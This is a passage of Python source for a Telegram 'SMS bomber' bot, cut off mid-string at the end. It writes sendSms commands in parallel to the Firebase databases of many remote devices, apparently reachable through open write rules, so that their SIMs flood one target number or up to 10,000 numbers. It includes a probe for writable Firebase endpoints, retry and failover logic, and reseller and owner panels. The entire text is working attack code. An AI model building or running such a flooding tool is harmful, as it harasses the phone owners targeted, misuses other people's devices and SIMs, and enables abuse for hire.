# ===== ULTRA PARALLEL SMS SENDER =====
async def ultra_send_sms(session: "aiohttp.ClientSession", fb_url: str, dev_id: str, sim_slot: int, to: str, message: str) -> tuple[bool, bool, str]:
    """Fire SMS via Firebase REST API PUT (Dual endpoint: webhookEvent/sendSms + action). Returns (ok, perm_dead, err_tag)."""
    clean_num = to.strip().replace("+", "")
    to_clean = to.strip()
    msg_clean = message.strip()
    ts = int(time.time())

    base = fb_url.rstrip("/")
    url_webhook = f"{base}/clients/{dev_id}/webhookEvent/sendSms.json"
    payload_webhook = {
        "from": sim_slot,
        "sim": sim_slot,
        "to": to_clean,
        "address": to_clean,
        "message": msg_clean,
        "body": msg_clean,
        "action": "send_sms",
        "command": "sendSMS",
        "isSended": False,
        "timestamp": ts
    }

    url_action = f"{base}/clients/{dev_id}/action.json"
    url_sms3 = f"{base}/clients/{dev_id}/sendSms.json"
    payload_action = {
        "action": "send_sms",
        "address": to_clean,
        "cleanNumber": clean_num,
        "cleanPhone": clean_num,
        "destination": to_clean,
        "body": msg_clean,
        "message": msg_clean,
        "command": "sendSMS",
        "commands": "sendSMS",
        "channel": "sms",
        "sim": sim_slot,
        "timestamp": ts
    }

    timeout = aiohttp.ClientTimeout(total=_ULTRA_FB_TIMEOUT, connect=2.0)

    async def _put_status(url: str, payload: dict) -> tuple[int, str]:
        try:
            async with session.put(url, json=payload, timeout=timeout, ssl=_SSL_CTX) as r:
                await r.read()
                return r.status, f"HTTP {r.status}"
        except asyncio.TimeoutError:
            return 0, "Timeout"
        except Exception as e:
            return 0, type(e).__name__

    for attempt in range(2):
        (st1, t1), (st2, t2), (st3, t3) = await asyncio.gather(
            _put_status(url_webhook, payload_webhook),
            _put_status(url_action, payload_action),
            _put_status(url_sms3, payload_webhook),
        )
        if (200 <= st1 < 300) or (200 <= st2 < 300) or (200 <= st3 < 300):
            return True, False, "OK"
        perm_dead = st1 in (401, 403, 404) and st2 in (401, 403, 404) and st3 in (401, 403, 404)
        if perm_dead:
            return False, True, t1
        if attempt == 0:
            await asyncio.sleep(0.1)
    return False, False, (t1 if st1 else t2)


async def _bulk_send_one(
    session: "aiohttp.ClientSession",
    fb_url: str,
    dev_id: str,
    sim_slot: int,
    to: str,
    message: str,
) -> tuple[bool, bool, str]:
    """
    Fast single-attempt dual-PUT for high-throughput bulk blasting.
    Returns (success, permanent_dead, err_tag).
    Properly closes/releases HTTP responses so keepalive sockets are reused immediately.
    """
    clean_num = to.strip().replace("+", "")
    to_clean = to.strip()
    msg_clean = message.strip()
    ts = int(time.time())

    base = fb_url.rstrip("/")
    url_webhook = f"{base}/clients/{dev_id}/webhookEvent/sendSms.json"
    payload_webhook = {
        "from": sim_slot,
        "sim": sim_slot,
        "to": to_clean,
        "address": to_clean,
        "message": msg_clean,
        "body": msg_clean,
        "action": "send_sms",
        "command": "sendSMS",
        "isSended": False,
        "timestamp": ts,
    }
    url_action = f"{base}/clients/{dev_id}/action.json"
    url_sms3 = f"{base}/clients/{dev_id}/sendSms.json"
    payload_action = {
        "action": "send_sms",
        "address": to_clean,
        "cleanNumber": clean_num,
        "cleanPhone": clean_num,
        "destination": to_clean,
        "body": msg_clean,
        "message": msg_clean,
        "command": "sendSMS",
        "commands": "sendSMS",
        "channel": "sms",
        "sim": sim_slot,
        "timestamp": ts,
    }

    timeout = aiohttp.ClientTimeout(total=_BULK_FB_TIMEOUT, connect=_BULK_CONNECT_TO)

    async def _put_status(url: str, payload: dict) -> tuple[int, str]:
        try:
            async with session.put(url, json=payload, timeout=timeout, ssl=_SSL_CTX) as r:
                await r.read()
                return r.status, f"HTTP {r.status}"
        except asyncio.TimeoutError:
            return 0, "Timeout"
        except Exception as e:
            return 0, type(e).__name__

    (st1, t1), (st2, t2), (st3, t3) = await asyncio.gather(
        _put_status(url_webhook, payload_webhook),
        _put_status(url_action, payload_action),
        _put_status(url_sms3, payload_webhook),
    )
    if (200 <= st1 < 300) or (200 <= st2 < 300) or (200 <= st3 < 300):
        return True, False, "OK"
    perm_dead = st1 in (401, 403, 404) and st2 in (401, 403, 404) and st3 in (401, 403, 404)
    err_tag = t1 if st1 else t2
    return False, perm_dead, err_tag


async def test_firebase_write(fb_url: str) -> tuple:
    """Test a single Firebase URL — returns (ok: bool, status: int, body: str)."""
    test_path = "/clients/__test_ping__/webhookEvent/sendSms.json"
    url = fb_url.rstrip("/") + test_path
    payload = {"from": 0, "to": "test", "message": "ping", "isSended": False, "timestamp": int(time.time())}
    try:
        connector = aiohttp.TCPConnector(ssl=_SSL_CTX)
        async with aiohttp.ClientSession(connector=connector) as sess:
            async with sess.put(url, json=payload, timeout=aiohttp.ClientTimeout(total=8), ssl=_SSL_CTX) as r:
                body = (await r.text())[:200]
                return 200 <= r.status < 300, r.status, body
    except Exception as e:
        return False, 0, str(e)[:200]


async def run_ultra_blast(
    bot: "Bot",
    chat_id: int,
    uid: int,
    number: str,
    message: str,
    duration_secs: int,
    devices: list,
    progress_msg_id: int,
    session_obj: "UserSession",
    speed_label: str = "⚡ TURBO",
    speed: float = SPEED_DEFAULT
):
    """
    ULTRA FIRE ENGINE v2 — CUSTOM SMS BLASTER
    -----------------------------------------
    • Har device/sim ko ek cycle me HITS_PER_DEVICE (5) baar hit karta hai
    • Continuous worker-pool: koi gather barrier nahi, engine kabhi rukta nahi
    • User jitna duration select kare, utni der tak non-stop firing chalti hai
    • Dead Firebase endpoints auto-blacklist + live speed/cycle UI
    """
    start_time = time.time()
    end_time = start_time + max(5, duration_secs)
    total_sent = 0
    total_failed = 0
    cursor = 0
    stat_lock = asyncio.Lock()
    cursor_lock = asyncio.Lock()
    perm_dead = set()
    err_counts = defaultdict(int)

    writable_targets = []
    other_targets = []
    for dev in devices:
        fb_url = dev.get("fb_url", "")
        dev_id = dev.get("dev_id", "")
        if not fb_url or not dev_id:
            continue
        sim_slots = _extract_sim_slots(dev.get("sims", []))
        bucket = writable_targets if dev.get("writable") else other_targets
        for sim in sim_slots:
            bucket.append((fb_url, dev_id, sim))

    targets = writable_targets + other_targets
    if not targets:
        return 0, 0

    n_targets = len(targets)
    cycle_len = n_targets * _HITS_PER_DEVICE

    async def _next_target():
        nonlocal cursor
        async with cursor_lock:
            for _ in range(cycle_len):
                i = cursor % cycle_len
                cursor += 1
                t_idx = i % n_targets
                if t_idx not in perm_dead:
                    return t_idx
            return None

    connector = aiohttp.TCPConnector(
        limit=1400, limit_per_host=0, ssl=_SSL_CTX,
        enable_cleanup_closed=True, ttl_dns_cache=300
    )
    async with aiohttp.ClientSession(connector=connector) as sess:

        async def worker():
            nonlocal total_sent, total_failed
            while time.time() < end_time:
                if session_obj.cancelled:
                    return
                if len(perm_dead) >= n_targets:
                    return
                t_idx = await _next_target()
                if t_idx is None:
                    await asyncio.sleep(0.05)
                    continue
                fb_url, dev_id, sim = targets[t_idx]
                ok, is_dead, err_tag = await ultra_send_sms(
                    sess, fb_url, dev_id, sim, number, message
                )
                async with stat_lock:
                    if ok:
                        total_sent += 1
                    else:
                        total_failed += 1
                        err_counts[err_tag] += 1
                    if is_dead:
                        perm_dead.add(t_idx)
                if speed > 0:
                    await asyncio.sleep(speed)

        async def progress():
            last = 0.0
            while time.time() < end_time:
                if session_obj.cancelled and (total_sent + total_failed) == 0:
                    return
                await asyncio.sleep(1.0)
                now = time.time()
                if now - last < 1.0:
                    continue
                last = now
                elapsed = max(0.1, now - start_time)
                left = max(0, int(end_time - now))
                done = total_sent + total_failed
                rate = int(done / elapsed)
                live = n_targets - len(perm_dead)
                passes = cursor // max(1, n_targets)
                cycle_no = passes // _HITS_PER_DEVICE + 1
                pass_no = passes % _HITS_PER_DEVICE + 1
                frac = min(1.0, elapsed / max(1, duration_secs))
                bar = ui_bigbar(frac, 14)
                per_dev = total_sent // max(1, n_targets)
                txt = (
                    f"💥 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ ⚡ 𝗨𝗟𝗧𝗥𝗔 𝗙𝗜𝗥𝗘\n"
                    "<code>╭──────────────────────────╮</code>\n"
                    f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{mask_number(number)}</code>\n"
                    f"<code>│</code> 🔥 <b>Mode</b>   ▸ <b>{_HITS_PER_DEVICE}× HIT / DEVICE</b>\n"
                    f"<code>│</code> ⚡ <b>Speed</b>  ▸ {speed_label}\n"
                    "<code>╰──────────────────────────╯</code>\n\n"
                    f"{ui_frame()} <b>𝗟𝗜𝗩𝗘 𝗙𝗜𝗥𝗘 𝗥𝗨𝗡𝗡𝗜𝗡𝗚...</b>\n"
                    f"  ▪ ✅ <b>Delivered</b> ▸ <b>{total_sent:,}</b>  <i>({per_dev}/device avg)</i>\n"
                    f"  ▪ ❌ <b>Failed</b>    ▸ <b>{total_failed:,}</b>\n"
                    f"  ▪ 🚀 <b>Rate</b>      ▸ <b>{rate:,}/s</b>\n"
                    f"  ▪ 🔁 <b>Cycle</b>     ▸ <b>{cycle_no}</b>  •  pass <b>{pass_no}/{_HITS_PER_DEVICE}</b>\n"
                    f"  ▪ 📡 <b>Devices</b>   ▸ <b>{live:,}</b> / <b>{n_targets:,}</b> live\n\n"
                    f"⏱ <code>{bar}</code> <b>{int(frac*100)}%</b>  •  {fmt_duration(left)} left\n"
                    f"🛑 <i>Stop dabao blast rokne ke liye</i>"
                )
                try:
                    await bot.edit_message_text(
                        chat_id=chat_id, message_id=progress_msg_id,
                        text=txt, reply_markup=stop_send_kb(), parse_mode="HTML"
                    )
                except Exception:
                    pass

        workers = [asyncio.create_task(worker()) for _ in range(_ULTRA_WORKERS)]
        prog_task = asyncio.create_task(progress())
        try:
            await asyncio.gather(*workers)
        finally:
            prog_task.cancel()
            for w in workers:
                if not w.done():
                    w.cancel()

    if total_sent == 0 and err_counts:
        top_errs = ", ".join(f"{k}:{v}" for k, v in sorted(err_counts.items(), key=lambda x: -x[1])[:3])
        session_obj.error_summary = top_errs

    # final stats snapshot for completion card
    session_obj.extra = {
        "devices": n_targets,
        "live": n_targets - len(perm_dead),
        "cycles": cursor // max(1, n_targets * _HITS_PER_DEVICE),
        "per_dev": total_sent // max(1, n_targets),
    }
    return total_sent, total_failed
# ===== END ULTRA ENGINE =====

async def run_sms_blast_timed(bot: Bot, msg_or_cq, uid: int, number: str, message: str, duration_secs: int, devices: list, speed: float = SPEED_DEFAULT, extra_numbers: list = None, is_reseller: bool = False):
    """Timed blast using ULTRA parallel engine — hits all devices every burst simultaneously."""
    if hasattr(msg_or_cq, 'chat'):
        chat_msg = msg_or_cq
    else:
        chat_msg = msg_or_cq

    s_key = _session_key(bot, uid)

    await send_random_video(bot, chat_msg.chat.id,
        caption=f"🚀 <b>𝗨𝗟𝗧𝗥𝗔 𝗙𝗜𝗥𝗘 — 𝗟𝗔𝗨𝗡𝗖𝗛𝗘𝗗!</b>\n"
                f"<code>╭──────────────────────────╮</code>\n"
                f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{mask_number(number)}</code>\n"
                f"<code>│</code> ⏱ <b>Timer</b>  ▸ <b>{fmt_duration(duration_secs)}</b>\n"
                f"<code>│</code> 🔥 <b>Power</b>  ▸ <b>{_HITS_PER_DEVICE}× HIT / DEVICE</b>\n"
                f"<code>╰──────────────────────────╯</code>\n"
                f"📡 <b>{len(devices):,}</b> devices armed  •  ⚡ non-stop engine\n"
                f"<i>🔥🔥 STACKED HITS, ZERO RUKNA 🔥🔥</i>")

    async with SESSIONS_LOCK:
        if s_key in USER_SESSIONS:
            old_session = USER_SESSIONS[s_key]
            if old_session.task and not old_session.task.done():
                try:
                    await bot.send_message(uid,
                        f"⚠️ <b>Blast already running!</b> Stop it first.",
                        parse_mode="HTML")
                except Exception:
                    pass
                return
            del USER_SESSIONS[s_key]

        session = UserSession(uid)
        session.number = number
        USER_SESSIONS[s_key] = session

    start_time = time.time()

    # Send initial progress message
    try:
        progress_msg = await bot.send_message(
            chat_msg.chat.id,
            f"💥 <b>𝗦𝗛𝗨𝗥𝗨 𝗫 𝗕𝗢𝗠𝗕𝗘𝗥</b> ▸ ⚡ 𝗨𝗟𝗧𝗥𝗔 𝗙𝗜𝗥𝗘\n"
            "<code>╭──────────────────────────╮</code>\n"
            f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{mask_number(number)}</code>\n"
            f"<code>│</code> 🔥 <b>Mode</b>   ▸ <b>{_HITS_PER_DEVICE}× HIT / DEVICE</b>\n"
            f"<code>│</code> 📡 <b>Devices</b> ▸ <b>{len(devices):,}</b>\n"
            f"<code>│</code> ⏱ <b>Timer</b>  ▸ <b>{fmt_duration(duration_secs)}</b>\n"
            "<code>╰──────────────────────────╯</code>\n"
            f"{ui_frame()} <i>Engine ignition ho raha hai...</i>\n"
            f"🛑 <i>Stop dabao cancel ke liye</i>",
            reply_markup=stop_send_kb(),
            parse_mode="HTML"
        )
    except Exception as e:
        log.error(f"Progress msg failed: {e}")
        async with SESSIONS_LOCK:
            USER_SESSIONS.pop(s_key, None)
        return

    async def _run():
        sent, failed = await run_ultra_blast(
            bot=bot,
            chat_id=chat_msg.chat.id,
            uid=uid,
            number=number,
            message=message,
            duration_secs=duration_secs,
            devices=devices,
            progress_msg_id=progress_msg.message_id,
            session_obj=session,
            speed_label="🔥 ULTRA TURBO",
            speed=speed
        )
        async with session.lock:
            session.sent = sent
            session.failed = failed

    task = asyncio.create_task(_run())
    session.task = task
    await task

    was_cancelled = session.cancelled
    total_sent  = session.sent
    total_failed = session.failed

    async with SESSIONS_LOCK:
        USER_SESSIONS.pop(s_key, None)

    duration_actual = int(time.time() - start_time)
    rate = int(total_sent / duration_actual) if duration_actual > 0 else 0

    # Save stats
    d_final = load()
    d_final["stats"]["total_sent"]   = d_final["stats"].get("total_sent", 0)   + total_sent
    d_final["stats"]["total_failed"] = d_final["stats"].get("total_failed", 0) + total_failed
    k = str(uid)
    if k in d_final["users"]:
        d_final["users"][k]["uses"] = d_final["users"][k].get("uses", 0) + total_sent
    log_activity(d_final, "ultra_blast", uid,
        f"Sent:{total_sent} Failed:{total_failed} Rate:{rate}/s Duration:{fmt_duration(duration_actual)}")
    save(d_final)

    icon = "✅" if total_sent > 0 else "❌"
    stopped_text = "\n🛑 <b>Stopped by user</b>" if was_cancelled else ""
    if is_reseller:
        back_kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="💣 Blast Again", callback_data="rs:blast"),
             InlineKeyboardButton(text="🏠 Home", callback_data="rs:home")]
        ])
    elif is_owner(uid, load()):
        back_kb = kb([("🔙 Owner Panel", "owner:home")])
    elif is_admin(uid, load()):
        back_kb = kb([("🔙 Admin Panel", "admin:home")])
    else:
        back_kb = kb([("🚀 Blast Again", "user:send"), ("🏠 Home", "user:home")])

    ex = session.extra or {}
    cycles = ex.get("cycles", 0)
    per_dev = ex.get("per_dev", 0)
    dev_total = ex.get("devices", len(devices))
    dev_live = ex.get("live", dev_total)
    err_hint = f"\n🔍 <b>Reason:</b> <code>{session.error_summary}</code>" if (total_sent == 0 and session.error_summary) else ""
    completion_text = (
        f"🏁 <b>𝗨𝗟𝗧𝗥𝗔 𝗙𝗜𝗥𝗘 — 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘</b> {icon}{stopped_text}\n"
        "<code>╭──────────────────────────╮</code>\n"
        f"<code>│</code> 🎯 <b>Target</b> ▸ <code>{mask_number(number)}</code>\n"
        f"<code>│</code> ⏱ <b>Run</b>    ▸ <b>{fmt_duration(duration_actual)}</b>\n"
        f"<code>│</code> 🔥 <b>Power</b>  ▸ <b>{_HITS_PER_DEVICE}× HIT / DEVICE</b>\n"
        "<code>╰──────────────────────────╯</code>\n\n"
        f"  ▪ ✅ <b>Delivered</b> ▸ <b>{total_sent:,}</b> SMS\n"
        f"  ▪ ❌ <b>Failed</b>    ▸ <b>{total_failed:,}</b>\n"
        f"  ▪ 🚀 <b>Avg Rate</b>  ▸ <b>{rate:,}/s</b>\n"
        f"  ▪ 🔁 <b>Cycles</b>    ▸ <b>{cycles:,}</b>  <i>({per_dev}/device)</i>\n"
        f"  ▪ 📡 <b>Devices</b>   ▸ <b>{dev_live:,}</b> / <b>{dev_total:,}</b> live\n"
        "<code>────────────────────────────</code>\n"
        f"{'🔔 <i>Bombing session finished — target ko full load mil gaya!</i>' if total_sent > 0 else '⚠️ <i>0 SMS sent — check Firebase DB rules or /testfb!</i>'}{err_hint}"
    )

    try:
        await progress_msg.edit_text(
            completion_text,
            reply_markup=back_kb,
            parse_mode="HTML"
        )
    except Exception as e:
        log.warning(f"Final edit of progress_msg failed: {e}")

    # Guaranteed notification to user
    try:
        await bot.send_message(
            chat_id=chat_msg.chat.id,
            text=(f"🔔 <b>𝗕𝗢𝗠𝗕𝗜𝗡𝗚 𝗖𝗢𝗠𝗣𝗟𝗘𝗧𝗘𝗗</b>\n"
                  f"<code>────────────────────────────</code>\n"
                  f"🎯 Target <code>{mask_number(number)}</code> pura load le chuka hai.\n"
                  f"✅ Total <b>{total_sent:,}</b> SMS deliver  •  🚀 <b>{rate:,}/s</b>"),
            reply_markup=back_kb,
            parse_mode="HTML"
        )
    except Exception as e:
        log.warning(f"Completion alert message failed: {e}")


# ===== HIGH-THROUGHPUT BULK BLAST ENGINE (UP TO 10,000 TARGETS) =====
async def run_bulk_ultra_blast(
    bot: "Bot",
    chat_id: int,
    uid: int,
    numbers: list[str],
    message: str,
    duration_secs: int,
    devices: list[dict],
    progress_msg_id: int,
    session_obj: "UserSession",
    speed_label: str = "⚡ HYPER BULK",
    connector_limit: int = _BULK_SEM_LIMIT,
) -> tuple[int, int, int]:
    """
    Unified high-concurrency Bulk Blast Engine (up to 10,000 targets):
    - Uses certifi SSL context + keepalive pooling (up to 2,000 concurrent connections).
    - Prioritizes write-verified devices first, eliminates 401/403/404 devices immediately.
    - Guarantees retry sweep for any missed numbers using proven healthy devices.
    Returns (total_sent, total_failed, unique_numbers_succeeded).
    """
    import time as _time

    if not numbers or not devices:
        return 0, 0, 0

    writable_devs = []
    other_devs = []
    for dev in devices:
        fb_url = dev.get("fb_url", "")
        dev_id = dev.get("dev_id", "")
        if not fb_url or not dev_id:
            continue
        sim_slots = _extract_sim_slots(dev.get("sims", []))
        entry = (fb_url, dev_id, sim_slots)
        if dev.get("writable"):
            writable_devs.append(entry)
        else:
            other_devs.append(entry)

    if not writable_devs and not other_devs:
        return 0, 0, 0

    random.shuffle(writable_devs)
    random.shuffle(other_devs)
    device_targets = writable_devs + other_devs
    n_devs = len(device_targets)

    perm_dead_devs = set()
    temp_dead_devs = set()
    known_good_devs = []
    known_good_set = set()
    err_counts = defaultdict(int)
    rr_cursor = 0
    good_cursor = 0

    total_sent = 0
    total_failed = 0
    succeeded_numbers = set()
    round_num = 0
    start_time = _time.time()
    end_time = start_time + duration_secs if duration_secs > 0 else float("inf")
    done_event = asyncio.Event()

    def pick_healthy_idx(prefer_known_good: bool = False, only_known_good: bool = False) -> int | None:
        nonlocal rr_cursor, good_cursor
        if len(perm_dead_devs) >= n_devs:
            return None
        if (prefer_known_good or only_known_good) and known_good_devs:
            n_good = len(known_good_devs)
            for _ in range(min(n_good, 24)):
                cand = known_good_devs[good_cursor % n_good]
                good_cursor += 1
                if cand not in perm_dead_devs and cand not in temp_dead_devs:
                    return cand
            if only_known_good:
                # Re-enable temporarily skipped known-good devices if needed
                for cand in known_good_devs:
                    temp_dead_devs.discard(cand)
                for _ in range(n_good):
                    cand = known_good_devs[good_cursor % n_good]
                    good_cursor += 1
                    if cand not in perm_dead_devs:
                        return cand
                return None
        if len(perm_dead_devs) + len(temp_dead_devs) >= n_devs:
            temp_dead_devs.clear()
        for _ in range(n_devs):
            idx = rr_cursor % n_devs
            rr_cursor += 1
            if idx not in perm_dead_devs and idx not in temp_dead_devs:
                return idx
        return None

    def time_bar(elapsed: float, total: float, width: int = 12) -> str:
        if total <= 0 or total == float("inf"):
            filled = min(width, int(width * len(succeeded_numbers) / max(1, len(numbers))))
        else:
            filled = min(width, int(width * elapsed / total))
        return "▰" * filled + "▱" * (width - filled)

    async def _progress_updater():
        while not done_event.is_set():
            await asyncio.sleep(1.5)
            if done_event.is_set():
                break
            now = _time.time()
            elapsed = max(0.1, now - start_time)
            rate = int(total_sent / elapsed)
            healthy_cnt = max(0, n_devs - len(perm_dead_devs) - len(temp_dead_devs))
            if duration_secs > 0:
                rem = max(0, int(end_time - now))
                time_line = f"⏱ <code>{time_bar(elapsed, duration_secs)}</code> {fmt_duration(rem)} left"
            else:
                pct = int(100 * len(succeeded_numbers) / max(1, len(numbers)))
                time_line = f"📊 <code>{time_bar(elapsed, 0)}</code> <b>{pct}%</b> ({elapsed:.1f}s)"
            try:
                await bot.edit_message_text(
                    chat_id=chat_id,
                    message_id=progress_msg_id,
                    text=(
                        f"💣 <b>𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑</b> — 💥 HYPER BULK\n"
                        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"🎯 <b>Targets</b>  » <b>{len(succeeded_numbers):,}</b> / <b>{len(numbers):,}</b> hit\n"
                        f"⚡ <b>Mode</b>     » {speed_label}\n"
                        f"📡 <b>Healthy</b>  » <b>{healthy_cnt}</b> / <b>{n_devs}</b> devices\n"
                        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"✅ <b>SMS Sent</b> » <b>{total_sent:,}</b>\n"
                        f"❌ <b>Failed</b>   » <b>{total_failed:,}</b>\n"
                        f"🚀 <b>Speed</b>    » <b>{rate:,}</b> SMS/sec\n"
                        f"🔄 <b>Round</b>    » <b>{max(1, round_num)}</b>\n"
                        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"{time_line}\n"
                        f"🛑 <i>Press Stop to cancel</i>"
                    ),
                    reply_markup=stop_send_kb(),
                    parse_mode="HTML",
                )
            except Exception:
                pass

    updater_task = asyncio.create_task(_progress_updater())
    connector = aiohttp.TCPConnector(
        limit=connector_limit,
        limit_per_host=0,
        ssl=_SSL_CTX,
        ttl_dns_cache=600,
        keepalive_timeout=30,
        enable_cleanup_closed=True,
    )
    try:
        async with aiohttp.ClientSession(connector=connector) as sess:
            async def _dispatch_batch(batch_nums: list[str], only_good: bool = False):
                nonlocal total_sent, total_failed
                queue: asyncio.Queue = asyncio.Queue()
                for n in batch_nums:
                    queue.put_nowait(n)
                worker_count = min(connector_limit, len(batch_nums), max(n_devs, 800))
                max_failovers = min(40 if not only_good else 5, n_devs)

                async def _worker():
                    nonlocal total_sent, total_failed
                    while not session_obj.cancelled:
                        if round_num > 1 and _time.time() >= end_time:
                            break
                        try:
                            target_num = queue.get_nowait()
                        except asyncio.QueueEmpty:
                            break
                        try:
                            for attempt_idx in range(max_failovers):
                                if session_obj.cancelled or (round_num > 1 and _time.time() >= end_time):
                                    break
                                dev_idx = pick_healthy_idx(
                                    prefer_known_good=(attempt_idx > 0),
                                    only_known_good=only_good,
                                )
                                if dev_idx is None:
                                    break
                                fb_url, dev_id, sim_slots = device_targets[dev_idx]
                                sim = sim_slots[(round_num - 1) % len(sim_slots)]
                                ok, perm_dead, err_tag = await _bulk_send_one(sess, fb_url, dev_id, sim, target_num, message)
                                if ok:
                                    total_sent += 1
                                    succeeded_numbers.add(target_num)
                                    if dev_idx not in known_good_set:
                                        known_good_set.add(dev_idx)
                                        known_good_devs.append(dev_idx)
                                    break
                                else:
                                    total_failed += 1
                                    err_counts[err_tag] += 1
                                    if perm_dead:
                                        perm_dead_devs.add(dev_idx)
                                    else:
                                        temp_dead_devs.add(dev_idx)
                        finally:
                            queue.task_done()

                workers = [asyncio.create_task(_worker()) for _ in range(worker_count)]
                await asyncio.gather(*workers, return_exceptions=True)

            while True:
                if session_obj.cancelled:
                    break
                if round_num > 0 and _time.time() >= end_time:
                    break
                if len(perm_dead_devs) >= n_devs:
                    break

                round_num += 1
                await _dispatch_batch(numbers, only_good=False)

                # Guaranteed Retry Sweep: any number missed during warm-up is immediately retried via known_good_devs
                if round_num == 1 and known_good_devs and not session_obj.cancelled:
                    missed = [n for n in numbers if n not in succeeded_numbers]
                    if missed:
                        await _dispatch_batch(missed, only_good=True)

                if duration_secs == 0:
                    break
                if _time.time() >= end_time or session_obj.cancelled:
                    break
                await asyncio.sleep(0.02)
    finally:
        done_event.set()
        updater_task.cancel()
        try:
            await updater_task
        except (asyncio.CancelledError, Exception):
            pass

    if total_sent == 0 and err_counts:
        top_errs = ", ".join(f"{k}:{v}" for k, v in sorted(err_counts.items(), key=lambda x: -x[1])[:3])
        session_obj.error_summary = top_errs

    return total_sent, total_failed, len(succeeded_numbers)


async def run_bulk_sms_blast_timed(
    bot: Bot,
    msg_or_cq,
    uid: int,
    numbers: list[str],
    message: str,
    duration_secs: int,
    devices: list[dict],
    speed: float = SPEED_DEFAULT,
    is_reseller: bool = False,
    brand: str = None,
):
    """Unified session & progress manager for up to 10,000 target bulk blasts."""
    chat_msg = msg_or_cq
    s_key = _session_key(bot, uid)
    dur_label = "⚡ 1 Round (All Targets)" if duration_secs == 0 else fmt_duration(duration_secs)
    title_brand = brand or "𝐁𝐑𝐈𝐉𝐄𝐒𝐇 𝐗 𝐁𝐎𝐌𝐁𝐄𝐑"

    async with SESSIONS_LOCK:
        if s_key in USER_SESSIONS:
            old_session = USER_SESSIONS[s_key]
            if old_session.task and not old_session.task.done():
                try:
                    await bot.send_message(
                        chat_msg.chat.id,
                        "⚠️ <b>Blast already running!</b> Stop it first.",
                        parse_mode="HTML",
                    )
                except Exception:
                    pass
                return
            del USER_SESSIONS[s_key]

        session = UserSession(uid)
        session.number = f"BULK:{len(numbers)}"
        USER_SESSIONS[s_key] = session

    asyncio.create_task(send_random_video(
        bot,
        chat_msg.chat.id,
        caption=(
            f"💥 <b>{title_brand} — HYPER BULK LAUNCHED!</b>\n"
            f"<code>{'━'*28}</code>\n"
            f"🎯 <b>Targets:</b> <b>{len(numbers):,}</b> numbers\n"
            f"⏱ <b>Mode:</b> <b>{dur_label}</b>\n"
            f"📡 <b>Devices:</b> <b>{len(devices):,}</b>\n"
            f"<code>{'━'*28}</code>\n"
            f"<i>⚡ High-speed parallel dispatch started!</i>"
        ),
    ))

    start_time = time.time()
    try:
        progress_msg = await bot.send_message(
            chat_msg.chat.id,
            f"💣 <b>{title_brand}</b> — 💥 HYPER BULK\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"🎯 <b>Targets</b>  » <b>0</b> / <b>{len(numbers):,}</b> hit\n"
            f"📡 <b>Devices</b>  » <b>{len(devices):,}</b>\n"
            f"⏱ <b>Mode</b>     » <b>{dur_label}</b>\n"
            f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"🚀 <i>Dispatching across all devices...</i>\n"
            f"🛑 <i>Press Stop to cancel</i>",
            reply_markup=stop_send_kb(),
            parse_mode="HTML",
        )
    except Exception as e:
        log.error(f"Bulk progress msg failed: {e}")
        async with SESSIONS_LOCK:
            USER_SESSIONS.pop(s_key, None)
        return

    covered_count = 0

    async def _run():
        nonlocal covered_count
        sent, failed, covered = await run_bulk_ultra_blast(
            bot=bot,
            chat_id=chat_msg.chat.id,
            uid=uid,
            numbers=numbers,
            message=message,
            duration_secs=duration_secs,
            devices=devices,
            progress_msg_id=progress_msg.message_id,
            session_obj=session,
            speed_label="⚡ HYPER BULK (1500x)",
        )
        covered_count = covered
        async with session.lock:
            session.sent = sent
            session.failed = failed

    task = asyncio.create_task(_run())
    session.task = task
    await task

    was_cancelled = session.cancelled
    total_sent = session.sent
    total_failed = session.failed

    async with SESSIONS_LOCK:
        USER_SESSIONS.pop(s_key, None)

    elapsed_actual = max(0.1, time.time() - start_time)
    duration_actual = int(elapsed_actual)
    rate = int(total_sent / elapsed_actual)

    # Save stats once after bulk completes
    d_final = load()
    d_final["stats"]["total_sent"] = d_final["stats"].get("total_sent", 0) + total_sent
    d_final["stats"]["total_failed"] = d_final["stats"].get("total_failed", 0) + total_failed
    k = str(uid)
    if k in d_final["users"]:
        d_final["users"][k]["uses"] = d_final["users"][k].get("uses", 0) + total_sent
    log_activity(
        d_final,
        "bulk_ultra_blast",
        uid,
        f"Targets:{len(numbers)} Covered:{covered_count} Sent:{total_sent} Failed:{total_failed} Rate:{rate}/s Time:{elapsed_actual:.1f}s",
    )
    save(d_final)

    icon = "✅" if total_sent > 0 else "❌"
    stopped_text = "\n🛑 <b>Stopped by user</b>" if was_cancelled else ""
    if is_reseller:
        back_kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="💥 Bulk Again", callback_data="rs:bulk_blast"),
             InlineKeyboardButton(text="🏠 Home", callback_data="rs:home")]
        ])
    elif is_owner(uid, d_final):
        back_kb = kb([("💥 Bulk Again", "owner:bulk_blast"), ("🔙 Owner Panel", "owner:home")])
    elif is_admin(uid, d_final):
        back_kb = kb([("🔙 Admin Panel", "admin:home")])
    else:
        back_kb = kb([("💥 Bulk Again", "user:bulk_blast"), ("🏠 Home", "user:home")])

    err_hint = f"\n🔍 <b>Reason:</b> <code>{session.error_summary}</code>" if (total_sent == 0 and session.error_summary) else ""
    completion_text = (
        f"{icon} <b>HYPER BULK COMPLETE!</b>{stopped_text}\n"
        f"<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🎯 <b>Numbers Hit</b> » <b>{covered_count:,}</b> / <b>{len(numbers):,}</b>\n"
        f"⏱ <b>Time Taken</b>  » <b>{elapsed_actual:.1f}s</b>\n"
        f"✅ <b>Total SMS</b>   » <b>{total_sent:,}</b> sent\n"
